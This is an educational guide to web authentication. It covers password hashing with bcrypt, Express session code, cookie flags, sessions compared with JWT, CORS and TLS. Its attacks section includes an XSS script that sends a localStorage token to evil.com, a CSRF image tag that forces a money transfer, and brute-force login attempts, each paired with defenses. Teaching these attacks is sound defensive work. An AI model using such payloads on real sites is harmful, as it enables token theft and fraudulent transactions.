# 00 — Authentication Fundamentals

> **Pre-req:** Basic HTTP knowledge.  
> **Goal:** Understand authentication vs authorization, sessions, cookies, password hashing — the building blocks before JWT and OAuth.

---

## 1 — Authentication vs Authorization

These are the **two most confused terms** in security.

| | Authentication (AuthN) | Authorization (AuthZ) |
|-|:---:|:---:|
| **Question** | "**Who** are you?" | "**What** can you do?" |
| **Analogy** | Showing your ID at the office gate | Your keycard only opens certain floors |
| **Happens** | First (login) | After authentication |
| **Example** | Email + password login | Admin can delete users, regular users can't |
| **Failure** | 401 Unauthorized | 403 Forbidden |

```
User → Login (email + password)
         │
         ▼ Authentication
  "Yes, this is Amit"
         │
         ▼ Authorization
  "Amit is an admin → can access /admin"
  "Amit is NOT a super-admin → cannot delete the database"
```

---

## 2 — How Passwords Work (NEVER Store Plain Text)

### 2.1 — The Problem

```
❌ NEVER DO THIS:
┌─────────────────────────────────┐
│ users table                     │
│ email              │ password   │
│ amit@shop.com      │ mypass123  │  ← If DB is hacked, all passwords exposed
│ priya@shop.com     │ abc456    │
└─────────────────────────────────┘
```

### 2.2 — Hashing

A **hash function** converts a password into a fixed-length string that **cannot be reversed**.

```
"mypass123"  → hash()  → "a1b2c3d4e5f6..."   (one-way)
"a1b2c3d4e5f6..." → ???  → IMPOSSIBLE to get "mypass123" back
```

### 2.3 — Why Basic Hashing Isn't Enough

```
Problem: Rainbow Tables (precomputed hash dictionaries)

"password"  → SHA256 → "5e884898da28..."    ← Attacker has this mapping
"123456"    → SHA256 → "8d969eef6eca..."    ← And this
"admin"     → SHA256 → "8c6976e5b541..."    ← And millions more

If your DB is hacked, they just look up the hash → instant password recovery
```

### 2.4 — Salt + Hash (The Right Way)

**Salt** = random string added to password before hashing. Makes every hash unique.

```
User 1: "mypass123" + "xK9mQ2" → hash() → "7f3a..."
User 2: "mypass123" + "pL4nR8" → hash() → "b2c1..."

Same password → DIFFERENT hashes! Rainbow tables are useless.
```

### 2.5 — bcrypt (Industry Standard)

```js
const bcrypt = require('bcrypt');

// REGISTRATION: Hash the password
async function registerUser(email, plainPassword) {
  // saltRounds = 10-12 is standard (higher = slower = more secure)
  const saltRounds = 10;
  const hashedPassword = await bcrypt.hash(plainPassword, saltRounds);
  
  // Store hashedPassword in DB (NOT plainPassword!)
  await db.query(
    'INSERT INTO users (email, password_hash) VALUES ($1, $2)',
    [email, hashedPassword]
  );
  
  // hashedPassword looks like:
  // "$2b$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy"
  //  ↑alg ↑cost ↑──── salt (22 chars) ────↑──── hash (31 chars) ────↑
}

// LOGIN: Verify the password
async function loginUser(email, plainPassword) {
  const user = await db.query('SELECT * FROM users WHERE email = $1', [email]);
  
  if (!user) {
    throw new Error('User not found');
  }

  // bcrypt extracts the salt from the stored hash and recomputes
  const isValid = await bcrypt.compare(plainPassword, user.password_hash);
  
  if (!isValid) {
    throw new Error('Invalid password');
  }

  return user;  // Authenticated!
}
```

<table><tr><td style="background:#22c55e20; padding:12px;">
<strong>✅ bcrypt handles everything:</strong><br/>
• Generates a random salt automatically<br/>
• Stores salt + hash together in one string<br/>
• <code>bcrypt.compare()</code> extracts salt and re-hashes for comparison<br/>
• Cost factor makes brute force slow (~100ms per attempt)
</td></tr></table>

### 2.6 — bcrypt Cost Factor

| Cost | Time per hash | Attempts/sec | Use case |
|:---:|:---:|:---:|---------|
| 8 | ~40ms | ~25 | Development only |
| **10** | **~100ms** | **~10** | **Standard production** |
| 12 | ~300ms | ~3 | High security |
| 14 | ~1s | ~1 | Maximum security |

> [!tip] Cost 10-12 is the sweet spot. Higher costs slow down login for legitimate users too.

---

## 3 — Session-Based Authentication (Traditional)

### 3.1 — How It Works

```mermaid
sequenceDiagram
    participant C as Browser
    participant S as Server
    participant DB as Session Store

    C->>S: POST /login {email, password}
    S->>S: Verify password (bcrypt)
    S->>DB: Create session {userId: 42, role: "admin"}
    DB-->>S: sessionId: "abc123"
    S-->>C: Set-Cookie: sessionId=abc123

    Note over C,S: All subsequent requests

    C->>S: GET /api/orders (Cookie: sessionId=abc123)
    S->>DB: Lookup session "abc123"
    DB-->>S: {userId: 42, role: "admin"}
    S-->>C: 200 OK + order data
```

### 3.2 — Implementation (Express + Redis)

```js
const express = require('express');
const session = require('express-session');
const RedisStore = require('connect-redis').default;
const Redis = require('ioredis');
const bcrypt = require('bcrypt');

const app = express();
app.use(express.json());

// Session middleware
const redis = new Redis();
app.use(session({
  store: new RedisStore({ client: redis }),
  secret: 'your-secret-key-change-this',
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: true,      // HTTPS only
    httpOnly: true,     // JavaScript can't access (XSS protection)
    maxAge: 24 * 60 * 60 * 1000,  // 24 hours
    sameSite: 'lax'     // CSRF protection
  }
}));

// LOGIN
app.post('/login', async (req, res) => {
  const { email, password } = req.body;
  const user = await db.findUserByEmail(email);
  
  if (!user || !(await bcrypt.compare(password, user.password_hash))) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }

  // Save user info in session (stored in Redis)
  req.session.userId = user.id;
  req.session.role = user.role;

  res.json({ message: 'Logged in', user: { id: user.id, name: user.name } });
});

// PROTECTED ROUTE
function requireAuth(req, res, next) {
  if (!req.session.userId) {
    return res.status(401).json({ error: 'Not authenticated' });
  }
  next();
}

app.get('/api/profile', requireAuth, async (req, res) => {
  const user = await db.findUserById(req.session.userId);
  res.json(user);
});

// LOGOUT
app.post('/logout', (req, res) => {
  req.session.destroy((err) => {
    res.clearCookie('connect.sid');
    res.json({ message: 'Logged out' });
  });
});
```

### 3.3 — Cookie Deep Dive

```
Set-Cookie: sessionId=abc123; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400
            ↑                  ↑       ↑         ↑        ↑             ↑
         The value           All      JS can't   HTTPS   Cross-site   24 hours
                             paths    read it    only     protection
```

| Cookie Flag | Purpose | Security Impact |
|------------|---------|----------------|
| `HttpOnly` | JavaScript can't access via `document.cookie` | ✅ Prevents XSS cookie theft |
| `Secure` | Only sent over HTTPS | ✅ Prevents network sniffing |
| `SameSite=Lax` | Not sent on cross-site POST | ✅ CSRF protection |
| `SameSite=Strict` | Never sent cross-site | ✅ Maximum CSRF protection |
| `Path=/` | Sent for all paths | Scope control |
| `Max-Age` / `Expires` | When cookie expires | Session lifetime |

---

## 4 — Token-Based Authentication (Modern)

### 4.1 — How It Works

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server

    C->>S: POST /login {email, password}
    S->>S: Verify password
    S->>S: Generate JWT token
    S-->>C: {token: "eyJhbG..."}

    Note over C,S: All subsequent requests

    C->>S: GET /api/orders<br/>Authorization: Bearer eyJhbG...
    S->>S: Verify token signature (NO DB lookup!)
    S-->>C: 200 OK + data
```

### 4.2 — Sessions vs Tokens — The Key Difference

| Feature | Session-Based | Token-Based (JWT) |
|---------|:---:|:---:|
| **State stored on** | Server (Redis/DB) | Client (token itself) |
| **Server lookup per request** | Yes (read session store) | **No** (just verify signature) |
| **Scaling** | Need shared session store | **Stateless** — any server can verify |
| **Revocation** | Easy (delete session) | Hard (token valid until expiry) |
| **Mobile-friendly** | ❌ Cookies are web-specific | ✅ Token in any header |
| **CSRF risk** | Yes (cookies auto-sent) | **No** (manually attached) |
| **XSS risk** | Lower (HttpOnly cookie) | Higher (if stored in localStorage) |
| **Best for** | Traditional web apps | APIs, mobile, microservices |

### 4.3 — The Stateless Advantage

```
Session-Based (3 servers):
  Server A ─┐
  Server B ──┼── ALL must access the SAME Redis/DB
  Server C ─┘    (shared state = scaling bottleneck)

Token-Based (3 servers):
  Server A ── has the SECRET KEY ── can verify ANY token
  Server B ── has the SECRET KEY ── can verify ANY token
  Server C ── has the SECRET KEY ── can verify ANY token
              (no shared state needed!)
```

---

## 5 — Common Security Attacks

### 5.1 — XSS (Cross-Site Scripting)

```
Attacker injects malicious JavaScript into your page:

<script>
  // Steal token from localStorage
  fetch('https://evil.com/steal?token=' + localStorage.getItem('token'));
</script>

Defense:
  ✅ Never store sensitive tokens in localStorage
  ✅ Use HttpOnly cookies for sessions
  ✅ Sanitize all user input
  ✅ Content Security Policy (CSP) headers
```

### 5.2 — CSRF (Cross-Site Request Forgery)

```
User is logged into shopkart.com (has session cookie)
User visits evil.com which has:

<img src="https://shopkart.com/api/transfer?to=attacker&amount=10000" />

Browser auto-sends the session cookie → Money transferred!

Defense:
  ✅ SameSite cookie attribute
  ✅ CSRF tokens (unique per form)
  ✅ Check Origin/Referer headers
  ✅ Token auth (tokens not auto-sent like cookies)
```

### 5.3 — Brute Force

```
Attacker tries millions of password combinations:
POST /login {email: "amit@shop.com", password: "password1"}   → 401
POST /login {email: "amit@shop.com", password: "password2"}   → 401
POST /login {email: "amit@shop.com", password: "password3"}   → 401
... millions more ...

Defense:
  ✅ Rate limiting (express-rate-limit)
  ✅ Account lockout after N failures
  ✅ CAPTCHA after failures
  ✅ bcrypt (slow hashing = slow brute force)
```

### 5.4 — Rate Limiting Implementation

```js
const rateLimit = require('express-rate-limit');

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // 15 minutes
  max: 5,                      // 5 attempts per window
  message: { error: 'Too many login attempts. Try again in 15 minutes.' },
  standardHeaders: true,       // RateLimit-* headers
  keyGenerator: (req) => req.body.email || req.ip  // Per email, not just IP
});

app.post('/login', loginLimiter, async (req, res) => {
  // ... login logic
});
```

---

## 6 — CORS (Cross-Origin Resource Sharing)

When your frontend and backend are on different domains.

### 6.1 — The Problem

```
Frontend: https://shopkart.com
Backend:  https://api.shopkart.com

Browser blocks the request! Different origin = blocked by default.
```

### 6.2 — How CORS Works

```
Browser sends:
  OPTIONS /api/orders HTTP/1.1        ← Preflight request
  Origin: https://shopkart.com
  Access-Control-Request-Method: POST

Server responds:
  Access-Control-Allow-Origin: https://shopkart.com
  Access-Control-Allow-Methods: GET, POST, PUT, DELETE
  Access-Control-Allow-Headers: Authorization, Content-Type
  Access-Control-Allow-Credentials: true

Browser: "OK, allowed!" → sends actual request
```

### 6.3 — CORS Configuration

```js
const cors = require('cors');

app.use(cors({
  origin: ['https://shopkart.com', 'https://admin.shopkart.com'],
  methods: ['GET', 'POST', 'PUT', 'DELETE', 'PATCH'],
  allowedHeaders: ['Content-Type', 'Authorization'],
  credentials: true,     // Allow cookies
  maxAge: 86400          // Cache preflight for 24 hours
}));
```

---

## 7 — HTTPS / TLS

### 7.1 — Why HTTPS Matters

```
HTTP (no encryption):
  Browser ──── "password=mypass123" ──── Server
                    ↑
              Anyone on the network can read this!

HTTPS (encrypted):
  Browser ──── "x8#kL2@mQ..." ──── Server
                    ↑
              Encrypted — only server can decrypt
```

### 7.2 — How TLS Handshake Works (Simplified)

```
1. Client → Server: "Hello, I support TLS 1.3, these ciphers"
2. Server → Client: "I choose this cipher, here's my certificate"
3. Client verifies certificate (trusted CA? right domain? not expired?)
4. Key exchange → Both derive shared secret
5. All further communication is encrypted with shared secret
```

---

## 8 — Authentication Methods Overview

| Method | How | Use Case |
|--------|-----|----------|
| **Basic Auth** | `Authorization: Basic base64(user:pass)` | Internal APIs, simple scripts |
| **Session + Cookie** | Server stores session, cookie has ID | Traditional web apps |
| **JWT Token** | `Authorization: Bearer <token>` | APIs, mobile, microservices |
| **API Key** | `X-API-Key: abc123` | Third-party API access |
| **OAuth 2.0** | Delegated auth via providers | "Login with Google" |
| **mTLS** | Both client AND server present certificates | Service-to-service |

---

## Interview Quick-Fire

<table><tr><td style="background:#f59e0b30; padding:12px;">

**Q: Authentication vs Authorization?**  
AuthN = who are you (login). AuthZ = what can you do (permissions). AuthN happens first, AuthZ depends on it.

**Q: Why bcrypt over SHA256?**  
bcrypt is intentionally slow (cost factor), includes built-in salt, specifically designed for passwords. SHA256 is fast (bad for passwords — easy brute force).

**Q: Session vs JWT?**  
Sessions = server-side state, easy to revoke, needs shared store. JWT = stateless, scalable, hard to revoke, contains claims. Microservices prefer JWT.

**Q: How to prevent CSRF?**  
SameSite cookies, CSRF tokens, check Origin header. Token-based auth is inherently CSRF-safe (tokens aren't auto-sent).

**Q: Where to store JWT on client?**  
HttpOnly cookie (most secure) or memory variable (refreshed on page load). NEVER localStorage (XSS vulnerable).

</td></tr></table>

---

## Self-Check

- [ ] I can explain authentication vs authorization with examples
- [ ] I know why we hash passwords and how bcrypt works
- [ ] I understand salt and why it defeats rainbow tables
- [ ] I can implement session-based auth with Express + Redis
- [ ] I know all important cookie flags and their security purpose
- [ ] I can compare session-based vs token-based authentication
- [ ] I understand XSS, CSRF, and brute force attacks and defenses
- [ ] I can configure CORS and explain why it exists
- [ ] I know the different authentication methods and when to use each

---

**Next →** [01-JWT-Complete-Guide.md](./01-JWT-Complete-Guide.md) — Deep dive into JSON Web Tokens, the standard for modern API auth
